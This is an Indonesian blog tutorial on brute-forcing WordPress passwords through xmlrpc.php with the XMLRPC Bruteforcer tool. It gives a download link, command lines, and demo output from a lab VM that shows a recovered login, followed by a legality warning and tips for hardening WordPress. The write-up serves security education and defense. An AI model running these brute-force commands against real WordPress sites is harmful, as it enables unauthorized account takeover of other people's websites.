---
title: Hack WordPress with XMLRPC Bruteforcer
date: '2019-11-08T11:58:00+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /hack-wordpress-with-xmlrpc-bruteforcer/
author: Danang Avan Maulana
categories:
- Hacking
- Hacking Tools
tags: []
description: Cara kerja brute force password WordPress lewat xmlrpc.php memakai tool XMLRPC Bruteforcer (Python 3), dan cara melindungi situs WordPress dari serangan ini.
wp_id: 2675
authors:
- dalpan
---

**XMLRPC Bruteforcer** adalah tool brute force berbasis Python 3 yang menargetkan WordPress lewat file `xmlrpc.php`. Menurut pembuatnya, untuk brute force lewat XML-RPC tool ini lebih cepat dibandingkan Hydra dan WPScan.

[![](xmlrpc-bruteforcer-tegal1337-681264.png)](xmlrpc-bruteforcer-tegal1337-681264.png)

Kali ini saya kembali membahas keamanan web, dengan fokus ke salah satu CMS paling populer, yaitu WordPress.

Salah satu serangan yang paling sering menyasar WordPress adalah **brute force**, yaitu mencoba menebak password dengan mencoba kombinasi dari sebuah *wordlist* satu per satu. Metode ini tidak dijamin berhasil, karena password yang benar belum tentu ada di wordlist.

## Kenapa lewat xmlrpc.php?

WordPress menyediakan **XML-RPC** (`xmlrpc.php`) agar aplikasi lain bisa berinteraksi dengan situs, misalnya untuk menerbitkan tulisan dari aplikasi. Beberapa method XML-RPC menerima username dan password, sehingga bisa dipakai untuk menebak password.

Yang membuatnya lebih berbahaya adalah method `system.multicall`, yang memungkinkan banyak percobaan login dikirim dalam **satu** request HTTP. Akibatnya, pembatasan percobaan login yang hanya menghitung request ke halaman `wp-login.php` bisa terlewati.

> **Penting:** gunakan tool ini hanya di WordPress lab milik sendiri atau pada target yang secara eksplisit mengizinkan pengujian brute force. Brute force ke sistem orang lain tanpa izin adalah tindak pidana.

## Cara pakai

Unduh script-nya di <https://github.com/kavishgr/xmlrpc-bruteforcer>.

```bash
python3 xmlrpcbruteforce.py http://target.local/xmlrpc.php passwords.txt username
python3 xmlrpcbruteforce.py http://target.local/xmlrpc.php passwords.txt userlist.txt
```

Jika muncul error `xml.etree.ElementTree.ParseError`, coba hapus `www` atau ubah `https` di URL target.

Demo pada VM lab:

```text
$ python3 xmlrpcbruteforce.py http://192.168.100.34/xmlrpc.php 10k-most-common.txt elliot

---------------Examining Target--------------------

[>] Target is vulnerable.

--=[Target: http://192.168.100.34/xmlrpc.php]=--

         [...Bruteforcing...]--=[Tried: 1000 passwords]=--
--=[Tried: 2000 passwords]=--
--=[Tried: 3000 passwords]=--
--------------- BRUTEFORCE SUCCESSFULL  ---------------
--=[User found]=--
Login: elliot
Password: ER28-0652
--=[Exiting...]=--
```

## Cara melindungi WordPress

- **Matikan XML-RPC** jika tidak dipakai, misalnya dengan plugin keamanan atau memblokir akses ke `xmlrpc.php` di konfigurasi web server.
- Gunakan **password yang panjang dan unik**, dan aktifkan **autentikasi dua faktor** untuk akun admin.
- Pasang pembatasan percobaan login yang juga mencakup XML-RPC, atau gunakan WAF.
- Jangan pakai username yang mudah ditebak seperti `admin`, dan batasi kebocoran username lewat halaman penulis (`/?author=1`) maupun REST API.
